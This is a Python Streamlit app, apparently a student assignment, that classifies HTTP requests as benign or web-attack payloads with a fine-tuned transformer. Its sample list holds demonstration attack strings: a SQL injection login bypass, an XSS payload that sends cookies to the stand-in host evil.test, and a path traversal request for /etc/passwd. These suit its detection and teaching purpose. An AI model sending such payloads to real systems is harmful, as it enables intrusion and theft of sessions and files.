"""Streamlit web application for web-attack request classification.

Loads a fine-tuned transformer model from the Hugging Face Hub and classifies
user-supplied HTTP requests, query strings, URL paths, or log entries as
either benign traffic or a potential web-attack payload.
"""

from __future__ import annotations

import os
from typing import Any

import streamlit as st
from transformers import pipeline

# ---------------------------------------------------------------------------
# Module-level constants (UPDATE STUDENT_ID and MODEL_REPO_ID before deploying!)
# ---------------------------------------------------------------------------
PATCH_VERSION: str = "Patch v1"
STUDENT_ID: str = "21329681"
MODEL_REPO_ID: str = "MelvilleMin/isom5160-hw3-web-attack"
MAX_INPUT_CHARS: int = 2000
MAX_TOKEN_LENGTH: int = 256
PREVIEW_TRUNCATE_CHARS: int = 120

LABEL_DISPLAY_MAP: dict[str, dict[str, str]] = {
    "benign": {
        "title": "Benign Request",
        "advice": "No web-attack pattern detected. Treat as normal traffic, subject to standard controls.",
        "status": "success",
    },
    "payload": {
        "title": "Web Attack (Payload)",
        "advice": "Suspicious attack pattern detected. Flag for security review or WAF rule verification.",
        "status": "error",
    },
    "label_0": {
        "title": "Benign Request",
        "advice": "No web-attack pattern detected. Treat as normal traffic, subject to standard controls.",
        "status": "success",
    },
    "label_1": {
        "title": "Web Attack (Payload)",
        "advice": "Suspicious attack pattern detected. Flag for security review or WAF rule verification.",
        "status": "error",
    },
}

SAMPLE_REQUESTS: list[dict[str, str]] = [
    {
        "name": "Normal product page request",
        "text": "GET /catalog/items?category=books&page=3&sort=newest HTTP/1.1",
    },
    {
        "name": "SQL Injection attempt",
        "text": "GET /login?username=admin' OR '1'='1'--&password=123 HTTP/1.1",
    },
    {
        "name": "Cross-Site Scripting (XSS) attempt",
        "text": "GET /search?q=<script>document.location='http://evil.test/?c='+document.cookie</script> HTTP/1.1",
    },
    {
        "name": "Path Traversal attempt",
        "text": "GET /files/download?path=../../../../etc/passwd HTTP/1.1",
    },
]


def print_patch_banner() -> None:
    """Print the clearly labelled submission patch identifier to stdout.

    Parameters:
        None.

    Returns:
        None.
    """
    print(f"Running Web-Attack Detection App ({PATCH_VERSION})")


def get_hf_token() -> str | None:
    """Retrieve the Hugging Face access token securely from secrets or env.

    Parameters:
        None.

    Returns:
        Token string if configured, otherwise ``None``.
    """
    try:
        if "HF_TOKEN" in st.secrets:
            token_val = str(st.secrets["HF_TOKEN"]).strip()
            if token_val:
                return token_val
    except Exception:
        pass

    env_token = os.environ.get("HF_TOKEN", "").strip()
    return env_token or None


@st.cache_resource(show_spinner="Loading fine-tuned model from Hugging Face Hub...")
def load_classifier(repo_id: str) -> Any:
    """Load and cache the fine-tuned text-classification pipeline on CPU.

    Parameters:
        repo_id: Hugging Face Hub repository ID of the fine-tuned model.

    Returns:
        A Hugging Face ``transformers.pipeline`` configured for CPU inference.
    """
    token = get_hf_token()
    return pipeline(
        task="text-classification",
        model=repo_id,
        tokenizer=repo_id,
        device="cpu",
        model_kwargs={"low_cpu_mem_usage": False},
        token=token,
        truncation=True,
        max_length=MAX_TOKEN_LENGTH,
    )


def validate_and_prepare_input(raw_text: str) -> tuple[str, str | None]:
    """Validate user input and truncate overly long requests safely.

    Parameters:
        raw_text: Unprocessed text entered by the user.

    Returns:
        Tuple of ``(cleaned_text, notice_message)``. ``cleaned_text`` is empty
        if the input is blank; ``notice_message`` is non-None when truncation
        occurred.
    """
    cleaned = raw_text.strip()
    if not cleaned:
        return "", None

    if len(cleaned) > MAX_INPUT_CHARS:
        truncated = cleaned[:MAX_INPUT_CHARS]
        notice = (
            f"Input exceeded {MAX_INPUT_CHARS} characters and was safely "
            f"truncated to {MAX_INPUT_CHARS} characters before classification."
        )
        return truncated, notice

    return cleaned, None


def classify_request(classifier: Any, request_text: str) -> dict[str, Any]:
    """Classify a single HTTP request or log string and format the result.

    Parameters:
        classifier: Cached Hugging Face text-classification pipeline.
        request_text: Validated request string to classify.

    Returns:
        Dictionary containing human-readable ``title``, ``raw_label``,
        ``confidence_pct``, ``advice``, ``status``, and ``preview``.
    """
    prediction = classifier(request_text)[0]
    raw_label = str(prediction.get("label", "unknown")).strip().lower()
    score = float(prediction.get("score", 0.0))

    label_info = LABEL_DISPLAY_MAP.get(
        raw_label,
        {
            "title": raw_label.capitalize(),
            "advice": "Review the request text manually to confirm risk.",
            "status": "info",
        },
    )

    preview = (
        request_text[:PREVIEW_TRUNCATE_CHARS] + "..."
        if len(request_text) > PREVIEW_TRUNCATE_CHARS
        else request_text
    )

    return {
        "title": label_info["title"],
        "raw_label": raw_label,
        "confidence_pct": score * 100.0,
        "advice": label_info["advice"],
        "status": label_info["status"],
        "preview": preview,
    }


def render_prediction(result: dict[str, Any]) -> None:
    """Display the formatted classification result for a non-technical reader.

    Parameters:
        result: Formatted prediction dictionary returned by ``classify_request``.

    Returns:
        None.
    """
    headline = f"**Prediction:** {result['title']} — **Confidence:** {result['confidence_pct']:.2f}%"
    if result["status"] == "error":
        st.error(headline)
    elif result["status"] == "success":
        st.success(headline)
    else:
        st.info(headline)

    st.progress(min(max(result["confidence_pct"] / 100.0, 0.0), 1.0))
    st.write(result["advice"])
    st.caption(f"Analysed input preview: `{result['preview']}`")


def main() -> None:
    """Render the Streamlit interface and handle user interactions.

    Parameters:
        None.

    Returns:
        None.
    """
    print_patch_banner()

    st.set_page_config(
        page_title="Web-Attack Detection Classifier",
        layout="centered",
    )

    st.title("Web-Attack Detection Classifier")
    st.caption(f"Student ID: {STUDENT_ID} | Model: `{MODEL_REPO_ID}` | Version: {PATCH_VERSION}")
    st.info(
        "Note: This application is a teaching prototype, not a production security control."
    )

    st.write(
        "Paste an HTTP request line, URL path, query string, or web server log entry "
        "below to check whether it appears benign or contains a web-attack payload."
    )

    if "request_input" not in st.session_state:
        st.session_state["request_input"] = ""

    with st.expander("Try a sample request"):
        cols = st.columns(2)
        for idx, sample in enumerate(SAMPLE_REQUESTS):
            if cols[idx % 2].button(sample["name"], key=f"sample_{idx}"):
                st.session_state["request_input"] = sample["text"]

    raw_input = st.text_area(
        label="HTTP Request or Log Entry",
        key="request_input",
        height=140,
        placeholder="Example: GET /search?q=laptop HTTP/1.1",
    )

    if st.button("Classify Request", type="primary"):
        cleaned_text, truncation_notice = validate_and_prepare_input(raw_input)
        if not cleaned_text:
            st.warning("Please enter a non-empty HTTP request or log entry before classifying.")
            return

        if truncation_notice:
            st.warning(truncation_notice)

        try:
            classifier = load_classifier(MODEL_REPO_ID)
            result = classify_request(classifier, cleaned_text)
            render_prediction(result)
        except Exception as exc:
            st.error(
                "Unable to load the model or classify this request. "
                f"Please verify the Hugging Face repository configuration. Details: {exc}"
            )


if __name__ == "__main__":
    main()
